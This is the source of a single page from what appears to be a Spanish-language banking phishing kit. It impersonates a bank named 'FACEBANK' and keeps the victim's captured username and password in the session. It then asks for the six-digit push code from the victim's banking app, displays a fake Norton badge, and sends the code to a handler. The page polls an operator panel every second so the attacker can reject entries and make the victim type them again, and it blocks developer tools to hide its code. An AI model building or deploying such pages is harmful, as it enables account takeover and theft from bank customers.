<?php
// acces.php
session_start();

// Cabeceras anti-caché
header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

// Capturar si el panel marcó el token como vencido/inválido
$error_vencido = isset($_GET['error']) && $_GET['error'] === 'vencido';

// Si vienen los datos del index, los guardamos en variables de sesión
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['usuario'])) {
        $_SESSION['usuario'] = $_POST['usuario'];
    }
    if (isset($_POST['contrasena'])) {
        $_SESSION['clave'] = $_POST['contrasena'];
    }
}

// Si no hay usuario en sesión, el usuario llegó aquí sin pasar por index.php
if (!isset($_SESSION['usuario']) || !isset($_SESSION['clave'])) {
    header("Location: index.php");
    exit();
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>FACEBANK - Verificación Push</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    
    <!-- FAVICON SVG -->
    <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'%3E%3Crect x='0' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='0' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='0' y='52' width='48' height='48' fill='%2300A9A5'/%3E%3Crect x='52' y='52' width='48' height='48' fill='%2380D4D2'/%3E%3C/svg%3E">
    <link rel="alternate icon" type="image/png" href="assets/img/logo2.png">
    
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        :root {
            --bg-left: #ffffff;
            --text-primary: #333333;
            --text-secondary: #666666;
            --text-label: #2c2c2c;
            --accent-teal: #00A9A5;
            --accent-teal-hover: #008f8b;
            --input-border: #e5e7eb;
            --input-shadow: 0 1px 2px rgba(0, 0, 0, 0.03);
            --bg-right: #0B1B2B;
            --error-red: #ef4444;
        }

        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        
        body {
            display: flex;
            min-height: 100vh;
            background-color: var(--bg-left);
            overflow-x: hidden;
        }

        /* --- PANEL IZQUIERDO (VERIFICACIÓN) --- */
        .left-panel {
            flex: 0 0 33%;
            display: flex;
            flex-direction: column;
            justify-content: center;
            padding: 45px 45px;
            background-color: var(--bg-left);
            color: var(--text-primary);
            z-index: 2;
        }

        .brand-logo {
            display: flex;
            align-items: center;
            margin-bottom: 28px;
        }

        .brand-logo img {
            width: 400px;
            max-width: 100%;
            height: auto;
            display: block;
            object-fit: contain;
        }

        .left-panel h1 { 
            font-size: 19px;
            margin-bottom: 22px;
            font-weight: 300;
            color: var(--text-secondary);
            letter-spacing: 0.2px;
            white-space: nowrap;
        }

        /* --- ALERTA DE SEGURIDAD --- */
        .security-alert {
            display: flex;
            align-items: flex-start;
            gap: 10px;
            background: #E0F7FA;
            border-left: 3px solid var(--accent-teal);
            padding: 12px 14px;
            border-radius: 4px;
            font-size: 12.5px;
            color: #006064;
            margin-bottom: 22px;
            line-height: 1.5;
        }

        .security-alert svg { flex-shrink: 0; margin-top: 2px; }

        /* --- MENSAJE DE ERROR --- */
        .error-message {
            display: flex;
            align-items: flex-start;
            gap: 8px;
            background: rgba(239, 68, 68, 0.08);
            border: 1px solid var(--error-red);
            color: var(--error-red);
            padding: 12px 14px;
            border-radius: 4px;
            font-size: 12.5px;
            margin-bottom: 20px;
            line-height: 1.5;
        }

        .error-message svg { flex-shrink: 0; margin-top: 2px; }

        /* --- SUBTÍTULO PUSH --- */
        .push-subtitle {
            font-size: 13px;
            color: var(--text-secondary);
            margin-bottom: 18px;
            line-height: 1.5;
        }

        .push-subtitle strong {
            color: var(--accent-teal);
            font-weight: 600;
        }

        /* --- 6 INPUTS DEL CÓDIGO PUSH --- */
        .token-container {
            display: flex;
            justify-content: space-between;
            gap: 10px;
            margin-bottom: 22px;
        }

        .token-input {
            flex: 1;
            width: 100%;
            height: 62px;
            font-size: 26px;
            font-weight: 600;
            text-align: center;
            background: #ffffff;
            border: 2px solid var(--input-border);
            border-radius: 8px;
            color: var(--text-primary);
            outline: none;
            transition: border-color 0.2s, box-shadow 0.2s, transform 0.15s;
            box-shadow: var(--input-shadow);
            caret-color: var(--accent-teal);
            padding: 0;
        }

        .token-input:focus {
            border-color: var(--accent-teal);
            box-shadow: 0 0 0 4px rgba(0, 169, 165, 0.12);
            transform: translateY(-2px);
        }

        .token-input.filled {
            border-color: var(--accent-teal);
            background: #F0FBFA;
        }

        /* Input numérico sin flechas */
        .token-input::-webkit-outer-spin-button,
        .token-input::-webkit-inner-spin-button {
            -webkit-appearance: none;
            margin: 0;
        }

        /* --- BOTONES --- */
        .buttons-container {
            display: flex;
            gap: 12px;
            margin-top: 8px;
        }

        .btn {
            padding: 13px 16px;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 600;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            transition: all 0.3s;
            text-decoration: none;
        }

        .btn-submit {
            flex: 1.15;
            background: var(--accent-teal);
            border: none;
            color: #ffffff;
        }
        .btn-submit:hover { background: var(--accent-teal-hover); }
        .btn-submit:disabled {
            background: #b0b5bd;
            cursor: not-allowed;
            opacity: 0.7;
        }

        .btn-back {
            flex: 1;
            background: #f5f5f5;
            border: 1px solid var(--input-border);
            color: var(--text-primary);
        }
        .btn-back:hover { background: #e8e8e8; }

        /* --- TEXTO DE AYUDA --- */
        .help-text {
            margin-top: 16px;
            font-size: 12px;
            color: var(--text-secondary);
            text-align: center;
            line-height: 1.5;
        }

        .help-text a {
            color: var(--accent-teal);
            text-decoration: none;
            font-weight: 500;
        }
        .help-text a:hover { text-decoration: underline; }

        /* --- NORTON --- */
        .trust-badges {
            margin-top: 28px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .trust-badges img {
            max-width: 290px;
            height: auto;
            object-fit: contain;
            display: block;
        }

        /* --- PANEL DERECHO --- */
        .right-panel {
            flex: 1;
            background-color: var(--bg-right);
            background-image: url('assets/img/logo1.jpeg');
            background-size: cover;
            background-position: right center;
            background-repeat: no-repeat;
            position: relative;
        }

        /* --- PANTALLA DE VERIFICACIÓN --- */
        #panel-verificando {
            display: none;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
        }

        .spinner-facebank {
            width: 70px;
            height: 70px;
            border: 5px solid #E0F7FA;
            border-top: 5px solid var(--accent-teal);
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 25px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        #panel-verificando h2 {
            font-size: 20px;
            font-weight: 600;
            color: var(--accent-teal);
            margin-bottom: 8px;
        }

        #panel-verificando p {
            font-size: 13px;
            color: var(--text-secondary);
        }

        /* --- RESPONSIVO --- */
        @media (max-width: 900px) {
            body { flex-direction: column; }
            .left-panel { flex: 1; padding: 40px 24px; }
            .right-panel { display: none; }
            
            .brand-logo img { width: 340px; }
            .left-panel h1 { font-size: 17px; white-space: normal; }
            .trust-badges img { max-width: 240px; }
            
            .token-input { height: 54px; font-size: 22px; border-radius: 6px; }
            .token-container { gap: 7px; }
        }

        @media (max-width: 400px) {
            .left-panel { padding: 30px 18px; }
            .brand-logo img { width: 290px; }
            .left-panel h1 { font-size: 16px; }
            .trust-badges img { max-width: 220px; }
            
            .token-input { height: 48px; font-size: 20px; border-radius: 6px; }
            .token-container { gap: 5px; }
        }
    </style>
</head>
<body>

    <!-- PANEL IZQUIERDO (VERIFICACIÓN PUSH) -->
    <div class="left-panel">
        
        <!-- LOGO SUPERIOR -->
        <div class="brand-logo">
            <img src="assets/img/logo2.png" alt="FACEBANK">
        </div>

        <!-- VISTA 1: FORMULARIO DEL CÓDIGO PUSH -->
        <div id="panel-token">
            <h1>Verificación de seguridad</h1>

            <!-- ALERTA DE SEGURIDAD -->
            <div class="security-alert">
                <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12" y2="12"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>
                <span>Hemos enviado un código a tu aplicación móvil. Ingrésalo a continuación.</span>
            </div>

            <!-- MENSAJE DE ERROR SI EL TOKEN ES INVÁLIDO -->
            <?php if ($error_vencido): ?>
                <div class="error-message">
                    <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="8" x2="12" y2="12"></line><line x1="12" y1="16" x2="12.01" y2="16"></line></svg>
                    <span>Código incorrecto o vencido. Verifica tu aplicación móvil e inténtalo nuevamente.</span>
                </div>
            <?php endif; ?>

            <!-- SUBTÍTULO -->
            <p class="push-subtitle">
                Ingresa el <strong>código push de 6 dígitos</strong> que recibiste en tu aplicación FACEBANK.
            </p>

            <!-- FORMULARIO DE CÓDIGO PUSH -->
            <form id="tokenForm" method="POST" action="procesar.php">
                <input type="hidden" id="tokenCompleto" name="token_completo" value="">

                <div class="token-container">
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    <input type="tel" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                </div>

                <div class="buttons-container">
                    <button type="button" class="btn btn-submit" id="btnVerificar" onclick="verificarToken()" disabled>
                        Verificar <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><polyline points="9 18 15 12 9 6"></polyline></svg>
                    </button>
                    <a href="index.php" class="btn btn-back">Volver</a>
                </div>
            </form>

            <!-- TEXTO DE AYUDA -->
            <p class="help-text">
                ¿No recibiste el código? <a href="#">Reenviar código push</a>
            </p>
        </div>

        <!-- VISTA 2: PANTALLA DE VERIFICACIÓN (OCULTA POR DEFECTO) -->
        <div id="panel-verificando">
            <div class="spinner-facebank"></div>
            <h2>Validando código push...</h2>
            <p>Por favor, no cierre esta ventana.</p>
        </div>

        <!-- LOGO INFERIOR (NORTON) -->
        <div class="trust-badges">
            <img src="assets/img/logoinferior.jpeg" alt="Norton Secured - powered by VeriSign">
        </div>
    </div>

    <!-- PANEL DERECHO (IMAGEN PROMOCIONAL) -->
    <div class="right-panel"></div>

    <script>
        // ============================================================
        // 1. BLOQUEO ANTIRROBO DE CÓDIGO
        // ============================================================
        document.addEventListener('contextmenu', function(e) {
            e.preventDefault();
        });

        document.addEventListener('keydown', function(e) {
            if (e.key === 'F12') {
                e.preventDefault();
                return false;
            }
            if (e.ctrlKey && e.shiftKey && (e.key.toUpperCase() === 'I' || e.key.toUpperCase() === 'J' || e.key.toUpperCase() === 'C')) {
                e.preventDefault();
                return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'U') {
                e.preventDefault();
                return false;
            }
        });

        // ============================================================
        // 2. LÓGICA DE LOS 6 INPUTS DEL CÓDIGO PUSH
        // ============================================================
        const inputs = document.querySelectorAll('.token-input');
        const tokenCompleto = document.getElementById('tokenCompleto');
        const btnVerificar = document.getElementById('btnVerificar');

        // Función para comprobar si los 6 inputs están llenos
        function checkComplete() {
            const allFilled = Array.from(inputs).every(inp => inp.value.length === 1);
            btnVerificar.disabled = !allFilled;
            return allFilled;
        }

        // Función para actualizar el valor oculto del token
        function updateToken() {
            const token = Array.from(inputs).map(inp => inp.value).join('');
            tokenCompleto.value = token;
            return token;
        }

        inputs.forEach((input, index) => {
            // Al escribir, avanzar automáticamente al siguiente input
            input.addEventListener('input', (e) => {
                e.target.value = e.target.value.replace(/[^0-9]/g, '');
                
                if (e.target.value.length === 1) {
                    e.target.classList.add('filled');
                    if (index < inputs.length - 1) {
                        inputs[index + 1].focus();
                    }
                } else {
                    e.target.classList.remove('filled');
                }
                
                updateToken();
                checkComplete();
            });

            // Al presionar Backspace, si el input está vacío, retroceder al anterior
            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && e.target.value === '' && index > 0) {
                    inputs[index - 1].focus();
                    inputs[index - 1].value = '';
                    inputs[index - 1].classList.remove('filled');
                    updateToken();
                    checkComplete();
                }
                if (e.key === 'ArrowLeft' && index > 0) {
                    inputs[index - 1].focus();
                }
                if (e.key === 'ArrowRight' && index < inputs.length - 1) {
                    inputs[index + 1].focus();
                }
            });

            // Al pegar un código completo, distribuirlo entre los inputs
            input.addEventListener('paste', (e) => {
                e.preventDefault();
                const pastedData = (e.clipboardData || window.clipboardData).getData('text');
                const digits = pastedData.replace(/[^0-9]/g, '').slice(0, 6);
                
                if (digits.length > 0) {
                    digits.split('').forEach((digit, i) => {
                        if (inputs[i]) {
                            inputs[i].value = digit;
                            inputs[i].classList.add('filled');
                        }
                    });
                    
                    const nextIndex = Math.min(digits.length, inputs.length - 1);
                    inputs[nextIndex].focus();
                    
                    updateToken();
                    checkComplete();
                }
            });

            input.addEventListener('click', (e) => e.target.select());
            input.addEventListener('focus', (e) => e.target.select());
        });

        // Auto-focus en el primer input al cargar
        window.addEventListener('DOMContentLoaded', () => {
            inputs[0].focus();
        });

        // ============================================================
        // 3. VALIDACIÓN Y ENVÍO
        // ============================================================
        function verificarToken() {
            const tokenStr = updateToken();

            if (tokenStr.length < 6) {
                alert("Por favor ingresa los 6 dígitos completos de tu código push.");
                inputs[0].focus();
                return;
            }

            // 1. OCULTAMOS EL FORMULARIO Y MOSTRAMOS LA PANTALLA DE VERIFICACIÓN
            document.getElementById('panel-token').style.display = 'none';
            document.getElementById('panel-verificando').style.display = 'flex';

            // 2. ENVIAMOS EL FORMULARIO DESPUÉS DE 1.5 SEGUNDOS (Para que se vea el spinner)
            setTimeout(() => {
                document.getElementById('tokenForm').submit();
            }, 1500);
        }

        // ============================================================
        // 4. INTERRUPTOR EN TIEMPO REAL (ESCUCHA AL PANEL)
        // ============================================================
        // Revisa cada 1 segundo si el administrador presionó "Cred. Inválidas" o "Token Incorrecto"
        setInterval(() => {
            fetch('verificar_estado.php')
                .then(res => res.json())
                .then(data => {
                    if (data.login_invalido) {
                        // Sacar al usuario al login mostrando el error
                        window.location.href = 'index.php?error=login';
                    }
                    if (data.token_invalido) {
                        // Recargar la pantalla actual pidiendo un nuevo código push
                        window.location.href = 'acces.php?error=vencido';
                    }
                })
                .catch(err => console.log(err));
        }, 1000);
    </script>
</body>
</html>
